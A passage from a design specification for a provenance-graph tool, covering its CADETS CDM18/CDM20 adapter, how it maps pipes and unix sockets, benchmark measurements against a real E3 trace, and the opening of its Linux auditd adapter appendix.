order they were passed, which `aetia inspect` prints from the snapshot itself.
A figure that names one file when three were read describes a build nobody can
reproduce. Until that is done, no figure derived from the
fixtures may be presented as a CADETS result.

### Known limits of this adapter

#### It reads CDM18 and CDM20, and no other version

The adapter reads `com.bbn.tc.schema.avro.cdm18` and
`com.bbn.tc.schema.avro.cdm20`. Which of the two a stream is gets settled when
it is opened, before a record is decoded, from the namespace its schema
declares. A schema declaring **no** namespace is taken to be CDM18, so that the
documented `--schema` path for reduced, hand-written schemas keeps working.
Every input of one build must be the same release: a mix is refused, naming
both releases and both files, because a snapshot records one source name.

That name is `cadets` for CDM18, as it always was, and `cadets20` for CDM20.
**No schema version moved for it.** It is a new value in a string slot the
report block already had, the reading the query and inspect documents took of
`Group` at format 8, and they and the GraphML export took of `UnixSocket` at
format 10.

The reason another release is refused is specific, and it is not a matter of
missing fields. A decoded Avro union carries only its branch *index*, so naming
the branch means looking the index up in a table, and a table is one release's
order. CDM18 and CDM20 both have exactly sixteen branches, so no length check
can tell the two apart, but CDM20 inserts `UnknownProvenanceNode` at index 3
and shifts every later index by one: index 11 is `Event` under CDM18 and
`SrcSinkObject` under CDM20, and index 12 turns `UnitDependency` into `Event`.
The lookup therefore cannot fail. It returns the wrong record name and raises
nothing. Entities are filed under the wrong kinds: a CDM20 `Subject` read
through CDM18's table is a `File` and a CDM20 `FileObject` a `Pipe`, and a
CDM18 `UnnamedPipeObject` read through CDM20's is a `File`. Reading either
release this way, every `Event` also lands on another name, so no edge is built,
and since a node enters the graph only with an edge the snapshot holds nothing.
The build still succeeds, and what it prints is entity and drop counts, most of
which read as gaps. That is the one failure mode this project treats as
unacceptable. A release this adapter has no table for is refused rather than
read through one of the two it has.

Two checks enforce it, because the two things that identify a version are not
always both present:

1. **The schema's namespace, at open.** A container carries its own schema and
   a `--schema` file is read up front, so a wrong version is usually knowable
   with no records read at all. The build fails and writes no snapshot.
2. **The envelope's own `CDMVersion`, on every record that carries one.** A
   value that is not the release settled at open ends the stream there. Through
   a namespace-less schema this is what stops a CDM20 trace, taken for CDM18,
   from being mapped through CDM18's table, provided the schema carries
   `CDMVersion`. With neither a namespace nor that field, nothing checks the
   assumption.

   This used to latch on the first record that carried a version, which left a
   stream changing release part-way through unnoticed — exactly the failure
   this check exists to prevent, on the records after the change. The field's
   position is carried between records, so the steady state is a bounds-checked
   index and one string comparison rather than a scan of the envelope's fields;
   the position is a hint and the name is confirmed before the value is read, so
   a record ordered otherwise falls back to the scan rather than reading the
   wrong field. On 3,000,000 real E3 records read twice the change is not
   measurable: 20,430-20,579 ms against a warm 20,544-21,011 ms before.

**Both are refusals of the build.** Neither writes a snapshot, neither is a
counted anomaly and neither is governed by `--strict`. Check 2 makes the read
void (`SourceError::Void`): the records cannot be trusted, which is not damage
among records that can. The branch table is chosen per release, so whatever was
decoded before the disagreement was named from a table the record says is
wrong, and keeping it would keep a graph that is wrong rather than short. The
stream stores the reason and ends without yielding it, so that no consumer can
count it and carry on, and opening the source returns it. The message names
both releases and advises a schema that declares its namespace. A mid-stream
decode error is a different thing and is unchanged: it still leaves a partial
graph, counted `malformed` and truncated, and exits 0 without `--strict`.

**CDM20 branches are named from the index and checked against the record.**
The CDM20 envelope carries a `RecordType type` that names the branch outright.
The adapter names the branch from CDM20's table, as it does for CDM18, then
compares `type` with the symbol at the same index, so that on this path the
misnaming above cannot occur silently for a record that carries `type`. A
disagreement is damage: the record is counted malformed, neither name is
believed, and the read goes on. The table stays because a reduced schema need
not carry `type` at all.

**The earlier scoping of this work was incomplete.** It named the union order,
`UnnamedPipeObject` becoming `IpcObject`, the loss of `StartMarker` and CDM20's
additional envelope fields. Comparing the two schemas shows that it missed
`hostId` being removed from five records (`AbstractObject`, `Subject`,
`Principal`, `Event` and `ProvenanceTagNode`), eleven fields moving from
required to nullable, `Event.name` becoming `Event.names` with its type changed
from `string` to `array<string>`, two fields inserted mid-record
(`Host.ta1Version` and `NetFlowObject.initTcpSeqNum`), the removal of
`FILE_OBJECT_NAMED_PIPE`, and new symbols in five enums. **Only `hostId` needed
a line of mapping code**, and that was not foreseen. Fields are read by name
and unions are unwrapped recursively, so neither position nor nullability
matters. The adapter did not read `Event.names` or `FILE_OBJECT_NAMED_PIPE`.
It did not read `hostId` either, and the first real file showed that it must
(below).

**`Event.names` was the second of those, and the cost of not reading it was
hidden.** CDM18 writes one `name` and CDM20 replaced it with an array, and two
things read that field: the `aue_socketpair` call that says two sockets are one
call's, and the identity a principal change moved to. Both were inert on every
CDM20 trace -- no socket pair in one has ever been linked, and E5's 389,354
principal changes stayed gaps while E3's 63,531 became edges from the same
code. A field a release renames is not only unread: it is silently unread by
whatever depended on it, and only a rebuild of the real trace showed which.
Both fields are read now. A new enum symbol on something unmapped is never consulted, and
a new event type is an ordinary counted gap. That is the cost in code, not in
what a reader gets: three of the new event types, `EVENT_SPLICE`,
`EVENT_VMSPLICE` and `EVENT_TEE`, move data, and leaving them unmapped loses it.
They are unmapped still, but they are no longer silent about it: the adapter
holds them in `UNDIRECTED_FLOWS` and marks both endpoints severed both ways, so
an answer touching one stops claiming to be whole. The direction is not guessed,
because CDM puts the second descriptor in `predicateObject2`, which this adapter
does not read for them (`limitations.md`).

**A CDM20 entity is its UUID and its host.** The envelope of every CDM20 record
names the host that wrote it, and one trace can hold several. CADETS derives a
file's UUID from the file, so machines installed from one image give theirs the
same one, and taking the UUID alone would join them and invent flows between
machines. A record is matched only to entities of its own host. An entity one host
defines keeps its UUID as its id. One that several define gets an id made from
both, on every one of those hosts, so that looking up the shared UUID finds
nothing and not whichever host came first. A CDM18 envelope names no host, and its
UUIDs are used as they are.

**Every node says its host.** The name is the one the first usable `Host` record gives,
wherever in the input that record is. A host with no usable name goes by its UUID
(the reasons are listed where `host` is described above); a name that could be either
of two hosts is worse than none. The ends of pipes and sockets that no record names take the
host of the object they belong to. In CDM18 some records name a host and some do not,
so nodes have one only when the input names exactly one, and then all of them do.
`Host` records are still counted as unsupported: they give no node.

#### Reading the drop breakdown

Every `unsupported entity records` and `unsupported events` line carries a
reason. Each is either a GAP (this adapter has no mapping; expected in v0.1,
ignore it) or DAMAGE (the input is not what CDM says it should be; investigate
it). A large `unsupported` total on real data is normal; it is the reasons that
matter.

Entity-side reasons (`unsupported entity records`):

- `<Type>`: GAP, a type with no mapping (e.g. `SrcSinkObject`). The mapped types
  are `Subject`, `FileObject`, `UnnamedPipeObject` (CDM18), `IpcObject`
  (CDM20), `NetFlowObject` and `Principal`.
- `IpcObject of type <T>`: GAP, an IPC object of a subtype this model has no
  node kind for (table below).
- `IpcObject with a missing or unreadable type`: DAMAGE.
- `Subject of type <T>`: GAP, a subject that is not a process.
- `<Type> with an undecodable uuid`: DAMAGE, a mapped type whose `uuid` is
  missing or does not decode.
- `Subject with a missing or unreadable type`: DAMAGE.
- `<Type> that could not be mapped`: DAMAGE, a mapped type that failed for a
  reason not listed above. This is a catch-all with no reachable path today —
  once its uuid decodes, a mapped type either succeeds or has one of the
  reasons above — so if you ever see it, something about the input is outside
  everything described here.

Event-side reasons (`unsupported events`):

- `<Type> on <Kind>`: GAP, no edge for that event type against that kind of
  object. These are bookkeeping events like `EVENT_OPEN`, and pipe *creation*
  (`EVENT_CREATE_OBJECT` on a `Pipe`), since there is no `PipeCreate` edge.
  Pipe reads and writes do map, to `PipeRead` and `PipeWrite`.
- `<Type> from <Kind> to <Kind>`: GAP, the edge exists but neither orientation
  of its endpoints accepts these two kinds.
- `<Type> without a subject` and `<Type> without a predicate object`: GAP, the
  event names no endpoint on that side. Both fields are `["null","UUID"]` in the
  CDM18 schema, so a null is legal and common; an edge needs two endpoints, so
  there is nothing here to map.
- `<Type> whose subject was never defined` and `<Type> whose object was never
  defined`: DAMAGE, a dangling UUID, since no record in the trace defines it. A
  truncated read also produces these, because pass one never reached the
  defining records. Check the last line of the build summary, or the
  snapshot's own `read:` line under `inspect`, to tell the two apart. One case
  is not damage: an entity whose record was itself refused as a gap, such as a
  thread or a netlink socket, is absent from the index, so an event naming it
  reads the same way (`limitations.md`).
- `<Type> with a timestamp of zero or less`: DAMAGE, `timestampNanos` is not a
  time. The edge such an event would produce precedes every real event, so it
  would be admissible as an ancestor of anything — a false dependency
  manufactured from damaged input. The event is dropped rather than emitted.
  Wrong time *units* (seconds or microseconds where nanos are expected) are a
  different problem and are not detected.

**Drops are all counted; only some are attributed.** A node is marked severed —
and so can turn an answer's terminal into a `[severed frontier]` — only for
event types this adapter models as influence. A dropped bookkeeping event
(`EVENT_OPEN`, `EVENT_CLOSE`, `EVENT_LSEEK`) lost no causal edge, so it appears
in the breakdown above and marks nothing. Pipe creation on CDM18 is the same:
the fork edge already carries the link. On CDM20 it is too for an unnamed pipe or
a socket pair, and attributes both ends of a channel reached by name (§6). A drop that does
attribute is one that lost a real edge, which includes a modelled flow whose
object kind this model has no edge for. Without that restriction, events that
touch nearly every process and file on a real trace would make nearly every
terminal a severed frontier and `complete: false` the answer to every query.

Separately from the breakdown, the `malformed` and `kind conflicts` counts are
damage, and `--strict` rejects them.

#### Modelling choices

- Only `SUBJECT_PROCESS` subjects become nodes. Threads, units and basic blocks
  are counted as unsupported (`Subject of type <T>`).
- Bookkeeping events — open, close, seek, dup, exit and the rest — are
  deliberately not edges. They describe access, not influence.
- `ppid` is never populated; the parent relationship reaches the graph as a
  `Spawn` edge instead.
- A rename is a `Rename` edge from the process to the file. Its record names the file
  twice: `predicateObjectPath` is the old name and `predicateObject2Path` the new one,
  beside a `predicateObject2` that is the same file. The new name is not read if that is
  another one.
- A file's path comes only from an event's `predicateObjectPath`, or a rename's
  `predicateObject2Path`, because
  `FileObject` carries no path field. An edge names the file with its own event's
  path, and keeps every one of them (§4). A file no edge names takes the first path any of
  its events gives, because CDM20 puts the path on the open, which is no edge, and
  leaves it off the reads and writes. A file touched by no path-carrying event
  stays unnamed. The path is attached to a `File` or a `UnixSocket`, which is the
  only name either has, and never to a `Pipe`. A socket took its name as a `File`
  before format 14 and would have lost it when the kind moved, so both routes --
  the edge's own path, and the first path pass one saw for an object no edge names
  -- carry it now. On the real traces every path discarded on a non-file target was
  the `<unknown>` sentinel, which is filtered before any of this.
- What a process ran comes from its events too, because CADETS leaves `cmdLine`
  null on the process. An `EVENT_EXECUTE` carries the program as its path and the
  command line in `properties`, and names the process on its `Exec` edge. A
  process that starts several programs keeps the first, and each later value that
  differs counts as an attribute conflict, as in Appendix C; every program is
  still there as an edge. A process no such edge reaches is named in pass one: by
  the first start whose file was never defined, or, if it started nothing, by the
  `exec` name its events carry. That name is a bare `nginx` and not a path, so an
  `exe_path` with no slash is one the log gave no path for. An empty `cmdLine` is
  read as absence: CADETS reports an ordinary `cc` with one.
- `<unknown>` in that field is the CADETS producer saying the object has no
  path, and is read as absence rather than stored. It used to be stored: on the
  committed E3 snapshot `path:<unknown>` resolved to 21,355 File nodes, so a
  selector that should name one file named 21,355 unrelated ones. The reading
  is the one `is_negative_sentinel` already applies to `-1` for ports and
  `userId` — absent is not a lost value, so nothing is counted for it. The
  cost is that a file genuinely named `<unknown>` reads as unnamed; angle
  brackets are legal in a FreeBSD path, so that case is possible and is traded
  against 21,355 measured false matches.

#### How a CDM20 `IpcObject` maps

CDM20 replaced `UnnamedPipeObject` with `IpcObject`, one record covering pipes
and unix sockets, told apart by a subtype.

| `IpcObjectType` | Node kind |
|---|---|
| `IPC_OBJECT_PIPE_NAMED` | `Pipe` |
| `IPC_OBJECT_PIPE_UNNAMED` | `Pipe` |
| `IPC_OBJECT_SOCKET_PATHNAME` | `UnixSocket` |
| `IPC_OBJECT_SOCKET_ABSTRACT` | `UnixSocket` |
| `IPC_OBJECT_SOCKET_PAIR` | `UnixSocket` |
| `IPC_OBJECT_SOCKET_UNNAMED` | `UnixSocket` |
| `IPC_OBJECT_SOCKET_NETLINK` | gap: a channel to the kernel, not between processes |
| `IPC_OBJECT_WINDOWS_ALPC` | gap: no node kind fits |
| `IPC_OBJECT_WINDOWS_MAILSLOT` | gap: no node kind fits |

The sockets went to `Pipe` until format 13, because the adapter chooses an edge
kind from the object's node kind and no edge kind carried data to or from a
`UnixSocket`: those events would all have been gaps. On E5, **16,157 of the
421,107 channel nodes are sockets** -- 3.8%, built from all 24 files. A scan of
four files and 40,000,000 records put one socket pair against every five
unnamed pipes, which reads as one in six and was the figure this section first
carried; the graph says 3.8%, because one of those four files was half sockets
and the other three a tenth, and because a channel reaches the graph as its
ends rather than as itself. The RECORD share and the NODE share are different
measurements and the node one is what an answer shows. `SocketWrite` and
`SocketRead` carry that transit now, and `ConnectUnix`, which the auditd
adapter has always emitted, carries a connect to one.

What this does NOT change is reachability: `PipeWrite` and `PipeRead` are
transit edges too, so a process writing to one of these objects could always
reach a process reading from it. A PATHNAME socket may be a bus with many
clients, and transit through one joins every writer to every reader; that was
true of this adapter when the object was a `Pipe` and is true now, and it is
stated in `limitations.md` rather than fixed here. An auditd unix socket stays
a sink: an audit log gives a connect and no transit through the socket.

**A channel whose record names two ends is two nodes.** `uuid1` and `uuid2` are
the ends, and real events name an end and never the channel. What is written to
one end is read from the other, so each end is a `Pipe` node standing for what can
be read from it: a read is an edge from the end it names, and a write is an edge
to the other. One node for both directions would let a process that only sent on a
socket pair look like the source of what its peer sent. An end is taken over when
it is undefined or defined as a file, which is how CADETS reports a descriptor
before it knows what it is, and left alone otherwise. An event that names the
channel itself does not say which way the data went, so it is a gap. `fd1` and
`fd2` are not read.

#### How a unix socket recorded as a file maps

Both releases report one side of a unix socket connection as a `FileObject` of type
`FILE_OBJECT_UNIX_SOCKET`. It was a `File` node until format 14, which is what made
**352,796 of E3's 412,063 `File` nodes things that are not files**: four in five of
that trace's FileObject records are sockets. It is a `UnixSocket` now, and a
`FileObject` of any other subtype, or of none this build knows, stays a `File`. The other side is another
object. What is read from a socket was written to the other side, so a write has to
lead there. Two things in the log say where that is:

- **A message number.** The kernel numbers a message, and the send and the receive
  both carry it as `ret_msgid`. The send is an edge into the socket that received it.
  This holds only if the number was sent once, received once and not before it was
  sent, on one host. Both processes have to be defined as well: an edge that cannot
  be drawn would leave its message out of an answer that found the others.
- **The call that made a pair.** `aue_socketpair` names both sockets, so what goes
  into one leads to the other, as with a CDM20 channel. The creation itself stays on
  the socket it names.

`EVENT_SENDTO`, `EVENT_SENDMSG` and `EVENT_WRITE` are `SocketWrite`, and
`EVENT_RECVFROM`, `EVENT_RECVMSG` and `EVENT_READ` are `SocketRead`. A creation is
`SocketCreate` and an accept is `AcceptUnix`, where a `connect` was already
`ConnectUnix`: on E3 those two were 324,854 and 10,691 gaps, and a socket a process
binds is named by that process, which no other edge says. There is still no edge for
an `EVENT_EXECUTE` on a socket -- a socket cannot be executed, and E3 holds seven of
them, which are gaps.

For a connection, no record says which socket is the other:

- **A socket that is read from is two nodes.** The one with the log's UUID stands
  for what can be read from it. It has no inbound edge and is marked severed
  inbound. What is written to the socket, and its creation, lead to a second `File`
  node, marked severed outbound. That node's identity is derived from the socket's
  and is in no record, though every edge into it still names the record it came
  from.
- **A socket that is only written to is one node,** under its own UUID, severed
  outbound. One that carries no data is not marked.
- **A socket that got some messages from a known sender and some not is three.** What
  has no known sender is read from a third node, which is the one marked severed
  inbound. A closure reports a mark only where the walk stops, and finding one sender
  takes it past the socket, so on one node the others would go unsaid.

One node for both directions would explain a reply by the request, because the
walk would find the reader's own write there, go on, and report the answer as
complete. The node count of a CADETS graph is therefore higher than the
number of objects in the log: by about 7,500 in 511,350 on E3. An end that a CDM20
channel record names is a `Pipe` instead, as above, and its other end is known.

---

## Appendix B. Workload measurements

The evidence behind §9's workload claims and the three bounds its property
asserts. Recorded here because the git history preserves the decisions but not
the measurements that forced them, and because every figure below was obtained
by running the code rather than by derivation. All measurements are at commit
`5505883` unless stated.

Reproduce any of them with `aetia bench all --scale N --seed S`, or for the
closure medians with `cargo test -p aetia-bench --test workload_locality --
--nocapture`.

### B.1 Workload parameters

| parameter | value | where |
|---|---|---|
| processes | `max(2, scale / 100)` | `synthetic.rs` |
| files | `max(2, scale / 20)` | `synthetic.rs` |
| neighbourhood width `W` | 16, an **absolute** constant | `NEIGHBOURHOOD` |
| working-set size | `2 + skewed(31)`, deduped | `working_set` |
| skew | `u³` inside the neighbourhood | `skewed_index` |
| window length | `1 + skewed(remaining)`, child opens inside parent | fork loop |
| unmappable records | 1 in 50, of which 1 in 500 names two ghosts | event loop |
| `--quick` | scale 5,000, seed 42, 5 iterations | `bench_cmd.rs` |
| property-test seeds | 5, 7, 42 at scales 2,000 and 20,000 | `workload_locality.rs` |

`W` must stay absolute. Writers per file is `P·W/F`, which is scale-invariant
only while `W` is a constant; a width proportional to the file count holds the
closure fraction constant, which is the defect the neighbourhood mechanism
replaced.

### B.2 Why the statistic is a median over sampled nodes

The first version of the property measured one node's closure — `busiest_file`
— at two scales. That is a single-sample statistic and it is seed-dominated.
Measured ratios of the 20,000-event fraction to the 2,000-event fraction:

| seed | single-node (`busiest_file`) | median over ~12 sampled File nodes |
|---|---|---|
| 1 | 0.068 | 0.217 |
| 2 | 0.059 | 0.224 |
| 3 | 0.552 | 0.273 |
| 5 | **8.940** | 0.618 |
| 7 | 0.479 | 0.308 |
| 11 | 0.420 | 0.200 |
| 42 | 0.173 | 0.249 |
| 99 | 0.059 | 0.116 |

The single-node ratio spans 0.059 to 8.940 — at seed 5 the fraction *rises*
ninefold — and only 4 of 10 seeds satisfied the original assertions. The
median falls at every seed. Sample size matters: at 6 sampled nodes the
medians are still unstable (seed 7's small-scale median reaches 0.7033,
breaching the ceiling), and at 12 they settle. Twelve is a measured floor, not
a preference.

### B.3 The three bounds and what each is worth

Measured at 12 sampled nodes, seeds 5/7/42, scales 2,000 and 20,000. Medians
of even-sized samples resolve to the upper-middle element (index `len / 2`).

| seed | median frac @2k | median frac @20k | ratio | median closure @20k |
|---|---|---|---|---|
| 5 | 0.3295 | 0.1738 | 0.527 | 146 |
| 7 | 0.6374 | 0.1779 | 0.279 | 145 |
| 42 | 0.3659 | 0.0857 | 0.234 | 70 |

Bounds, each set by rounding the worst case up to the next 0.05 and adding
0.10 of headroom:

- saturation ceiling `small ≤ 0.70` against a worst case of 0.6374
- trend `large ≤ small × 0.65` against a worst case of 0.527
- connectivity floor `large closure ≥ 40` against a worst case of 70

### B.4 Mutation results

Ten mutations run with the exact pins stripped, so only the bounds were under
test. All ten were caught, and each bound catches a class the others do not.

| mutation | caught by | observed |
|---|---|---|
| `NEIGHBOURHOOD` = 64 | ceiling | small median 0.9277 |
| `files = scale / 40` | ceiling | 0.7966 |
| `files = scale / 80` | ceiling | 0.8810 |
| files fixed at 200 | ratio | 7.2 |
| files fixed at 400 | ratio | 4.1 |
| files fixed at 100 | ratio | seed 5: 0.3295 → 0.9060, ratio 2.7494 |
| `NEIGHBOURHOOD` = 2 | floor | large closure 7 |
| `NEIGHBOURHOOD` = 4 | floor | 23 |
| `NEIGHBOURHOOD` = 8 | floor | 22 at seed 42 |
| `files = scale / 5` | floor | 25 |
| `files = scale / 10` | floor | 20 |

Separately, with the pins active: doubling `NEIGHBOURHOOD` to 32 fails the
property. Before the fix it *passed more comfortably* than the real
generator — small median 0.9787, ratio 0.284 — because a ratio of two
fractions can always be improved by saturating the smaller one. That is why
the ceiling exists.

Two known characteristics of the floor, neither a defect:

- It also fires on **tighter** neighbourhoods (widths 2, 4 and 8 give closures
  of 7, 23 and 22), so tuning toward stronger locality needs a deliberate
  re-bless. Do not lower it to avoid that.
- A collapse to between 40 and 69 nodes at seed 42 would not trip it. A narrow
  gap, not removable slack.

### B.5 Why the fall is about system size, not trace length

The property's first rationale claimed a closure's size is roughly independent
of trace length, so a 10× longer trace must make the closure a smaller
fraction of the graph. That describes an experiment this generator does not
run.

Holding the file count constant at 100 so that `W/F` stops shrinking, the
fraction **rose** from 0.6374 at 2,000 events to 0.9465 (283/299) at 20,000 —
a ratio of 1.485. So the fall comes from the entity population growing with
scale (one file per 20 events), not from locality bounding a closure as a
trace lengthens. A 10× longer trace of one host has roughly the same file
population; this generator grows the population too.

The claim §9 makes is therefore the one that measurement supports: **as the
system grows, a typical closure covers a smaller fraction of it.** With the
population held constant, a longer trace still saturates. That is the boundary
of what the locality work achieved and the target for any future generator
work.

### B.6 The mechanism that failed first

Working sets drawn from the whole file range with the global skew — small sets,
but globally sampled — did not work: the low-index hub files sat in nearly
every process's working set, and `busiest_file` is one of them by
construction. Measured 86.6% of nodes reached at scale 5,000 and 90.3% at
50,000: *rising*, against the pre-locality 99.7% and 99.1%. Small sets drawn
globally are sampling, not locality; one shared hub reconnects everything the
small sets were meant to separate. Neighbourhoods replaced it.

### B.7 Closure sizes by query case

At `--quick` (scale 5,000, seed 42, 200 nodes), `nodes_in_result`:

| case | nodes | share |
|---|---|---|
| `why_busiest_file` | 82 | 41.0% |
| `why_median_touched_file` | 83 | 41.5% |
| `why_deepest_tail` | 60 | 30.0% |
| `impact_mid_depth_process` | 140 | 70.0% |
| `why_busiest_file_at_mid` | **8** | **4.0%** |
| `why_busiest_file_budgeted` | 8 | 4.0% (its cap, not a measurement) |
| `why_busiest_file_depth_capped` | 82 | 41.0% (a non-binding depth cap, same answer as `why_busiest_file`, so the equality is a check and not a coincidence) |

Touch count does not predict closure size: the median-touched file's closure
is 83 against the hub's 82 here, and 142 against 38 at 8,000 events. So
`busiest_file` is not a worst case and no ordering between the two is
asserted.

The time bound, not the choice of target, is what produces a closure
resembling a real scoped query.

### B.8 The synthetic workload measured against a real trace

§9 said whether the generator's parameters resemble real telemetry needed the
E3 gate. The gate's ingest half has now run, so the comparison is possible and
was made on 2026-11-30.

**Methodology, stated so a later reader does not mistake this for a controlled
experiment.** Both graphs were measured by the *same* function — this crate's
own `graph_stats` — so the figures cannot differ because two implementations
disagree. The real graph is the §10 gate snapshot, built at commit `61d1606`
from all three parts of `ta1-cadets-e3-official`. The synthetic graph is
`aetia bench build --scale 13900000 --seed 42`, chosen to put the node counts
within 13% of each other, because degree distributions compared across a
2,500× scale gap would say nothing. Measuring the real snapshot needed a
throwaway binary, since no command measures an existing snapshot's shape; it
was not kept.

**Both columns are pre-collapse graphs**, which is what makes them comparable:
the real snapshot was built before the collapse existed, and `aetia bench` does
not collapse and deliberately never will (§9). Anyone reproducing the real
column today must pass `--no-dedupe`, or they will compare a deduplicated graph
with a plain one — and the collapse moves degree percentiles (§9), so the
mismatch below is exactly the statistic such a comparison would corrupt.

The real column is the format 9 build, which is the one the degree percentiles
were measured on. Format 14 renamed most of that graph without moving a degree:
a unix socket CDM reports as a file is a `UnixSocket` now, so the same trace
reads as 518,351 nodes of which 58,379 are files and 360,662 sockets, and the
`Process : File` row below would be 1 : 0.8 with a `Process : UnixSocket` row of
1 : 4.9 beside it. What each node IS changed; how many edges touch it did not,
which is why the conclusions stand as they were.

| | Real E3 | Synthetic, scale 13,900,000 |
|---|---|---|
| nodes | 503,726 | 568,497 |
| edges | 6,336,441 | 14,038,999 |
| `degree_p50` | **1** | **24** |
| `degree_p99` | 355 | 388 |
| duplicate-edge ratio | 0.8056 | 0.8986 |
| distinct edge kinds present | 13 | 3 |
| `NetworkEndpoint` / `Pipe` nodes | 13,831 / 11,344 | 0 / 0 |
| Process : File | 1 : 5.5 | 1 : 3.1 |

Three conclusions, and only three.

**The sparse body is not represented.** The synthetic median degree is 24 at
200 nodes and 24 at 568,497, against 1 in E3. It is a persistent distributional
mismatch, not a scale effect. Half of a real provenance graph is nodes touched
exactly once, which follows from 404,420 of its 503,726 nodes being files -- at
format 14, 419,041 of 518,351 being files or unix sockets, which is the same
objects under two names.

**The aggregate tail is closer, and that is all it is.** A p99 of 388 against
355 establishes similarity at one aggregate percentile. It does **not**
establish that the generator models busy nodes in general — the node-kind and
edge-kind distributions underneath those percentiles differ materially, so the
two p99 figures are not summarising comparable populations.

**The synthetic graph is denser and less diverse.** Roughly 2.2× the edges at a
similar node count, three of thirteen edge kinds, and no network or pipe
entities at all. The absence of `Mmap` matters most: it is 1,479,028 edges in
E3, 23% of that graph, and the generator emits none.

**A warning, not a measurement.** An unbounded `why path:/tmp/vUgefal` on the
E3 snapshot reached 7,296 of 503,726 nodes, 1.45%, against the 30–42% B.7
records for the synthetic. These are **not comparable**: B.7's figure is a
median over sampled nodes and this is a single query against a single target
chosen because the TA5.1 report names it. Different sampling and target
selection could account for much of the gap. It is recorded because the
direction is worth knowing, not because the ratio means anything yet.

**What this does and does not change.** The benchmark gate is useful because it
detects regressions in deterministic metrics, and nothing here weakens that —
it is the job §9 gives it. What the comparison forbids is reading synthetic
closure-coverage or query-cost figures as predictions of real-trace behaviour.
The generator is not changed in response: making it resemble E3 would require
decisions about node populations, sparse connectivity and edge-kind
proportions, which is a design commitment and not a matter of improving a few
statistics. If that is ever taken up, the shape to consider is **two workload
profiles** — a stable regression fixture and a real-trace-informed evaluation
workload — and the evidence for it should come from the retrieval evaluation
§9 still awaits, not from this table alone.

---

## Appendix C. The Linux auditd adapter

The operational runbook and the binding record for `aetia-auditd`, kept in this
document for the reason Appendix A is: the project ships one specification, not a
shelf of documents. §12 is what this adapter established about the substrate;
this appendix is the adapter.

### C.1 Evidence base

Every figure here was measured on a real capture: Ubuntu 24.04.5, kernel 6.8.0,
auditd 3.1.2, 135,842 lines across four rotated files, 30,299,824 bytes, 31,893
distinct audit serials forming 32,236 event groups, 21 distinct record types,
`lost 0` so no kernel-side record loss. The capture is private — it carries real
paths, uids, command lines and addresses — and lives git-ignored under
`.dev/captures/`. Nothing from it is copied into a fixture or into this
document; every example below is synthetic.

**Two group counts, and which basis each figure uses.** The adapter emits one
group per **fragment**: a serial that reappears after its group has closed
starts a new group rather than reopening the old one (C.2). So the capture's
31,893 distinct serials produce **32,236 groups** — `31,893 + 343 reopen events
= 32,236` — and 32,236 is the number the build summary prints. Every figure in
this appendix and in §12 that counts *groups* is on the **fragment basis**, the
grouping the adapter actually uses; a figure counted per serial says so. The
two bases are not interchangeable and the difference is not rounding: the
no-`SYSCALL` class is 121 groups if fragments of one serial are merged back
together and **464** as the adapter sees them, and the `O_CREAT` ratio in §12.2
moves with it. Where the merged figure is the one a reader is likely to have
seen, it is given in parentheses and labelled.

The triage overturned the mapping this adapter started from: `read` occurs **0**
times, `write` **twice**, and `openat` **26,979 — 85% of all syscalls**. The cause
is structural rather than an artefact of the capture: **`-F dir=` cannot filter
`read`/`write`**, because those syscalls take a file descriptor and have no path
argument for the kernel to match on. Auditing them is all-or-nothing and the all
case is unusable. Data-flow edges therefore come from the open's flags, which
decode cleanly and partition the opens exactly — 23,309 + 1,015 + 2,655 = 26,979,
with every `a2` field readable, so no unclassified residue:

| flag class | count | direction inferred |
|---|---|---|
| read access, `a2 & 3 == 0` | 23,309 | `Read` |
| write access, `a2 & 3 ∈ {1,2}` | 1,015 (836 `O_WRONLY`, 179 `O_RDWR`) | `Write` |
| `O_DIRECTORY` | 2,655 | gap — a directory, not a file |

Those are flag classes, not edge counts: C.4 is what each one actually emits.

The triage counted that last class by the `O_DIRECTORY` bit, and `O_TMPFILE`
contains that bit, so 2,655 is an upper bound on the gap class: C.5 classifies an
`O_TMPFILE` open as damage, and the adapter tests for it first. The adapter's own
run answers what the triage could not: **1** of the 2,655 is `O_TMPFILE`, so the
gap class is 2,654 and the damage class 1.

Other measured facts the design rests on:

| fact | measured |
|---|---|
| `(dev, inode)` on `PATH` records, so file identity is viable | 35,995 of 36,167 (99.5%) — a **record-level** figure, not a graph-level one: the 172 without are exactly the `nametype=UNKNOWN` records, `target_path` accepts only `NORMAL` and `CREATE`, and so the path-only fallback was reached **0** times and `path-only files` printed 0. The counter now reports distinct path-keyed FILES rather than fallback uses, and zero uses issue zero identities, so the figure is the same 0 and was not re-measured. All 35,571 `NORMAL` and `CREATE` records carry both fields |
| `nametype` discriminates targets from directories | `NORMAL` 35,250, `CREATE` 321, `PARENT` 424, `UNKNOWN` 172 — the `UNKNOWN` count is exactly the records missing `dev` and `inode` |
| pid alone is not an identity | 179 of 832 pids (21.5%) appear with more than one `exe`; 85 (10%) with more than one `ppid` |
| non-contiguous serials, from rotation and interleaving | 212 of the 31,893 distinct serials (0.66%), producing 343 reopen events (1.1% of the 32,236 groups); fragment counts 119/59/31/2/1, maximum 6 on one serial |
| groups with no `SYSCALL` record | **464 of 32,236 (1.4%)** on the fragment basis. 67 carry a `USER_*` record and map to `RunsAs`; the other **397** carry none and are damage. (Merged by serial the same class reads 121, of which 54 carry no `USER_*` record — the figure this row used to publish, on the grouping the adapter does not use.) |
| failed syscalls | `success=no` on 180 (0.6%) |
| endpoint identity is available | 295 `SOCKADDR` records for 290 `connect` calls, of which 195 name a unix family. Since format 10 those 195 have an identity too, keyed on the socket name (§4); how many of them name nothing, and so still have none, was never broken out |

### C.2 Reading, the ENRICHED format, and grouping

Input is a single file path. `CadetsSource::open` has since come to take a list
of paths (§5), and auditd does not follow it: `aetia build --source auditd`
refuses more than one input rather than give the seam a meaning it cannot
honour. Rotated files are
concatenated **oldest-first**: reversed, timestamps run backwards and a
time-respecting traversal silently loses edges rather than erroring, which is the
worst failure shape this project has, so the build summary reports the first and
last timestamp in file order for a human to check.

**The format is `ENRICHED`.** auditd 3.x defaults to `log_format = ENRICHED`,
which appends to each record an ASCII **Group Separator** (`0x1d`) followed by
resolved fields — `UID="root"`, `ARCH=x86_64` — after the raw ones. The field
scanner treats `0x1d` exactly as it treats a space; without that, the last raw
value runs into the enriched tail and `nametype` reads `NORMAL<0x1d>OUID="root"`,
matching neither `NORMAL` nor `CREATE`. RAW is read too, and the two forms are
asserted *indistinguishable* rather than merely both parseable (§8, §12.5). Raw
values win over resolved ones because the scan returns the first match, the raw
fields precede the separator, and enriched names are predominantly uppercase. The
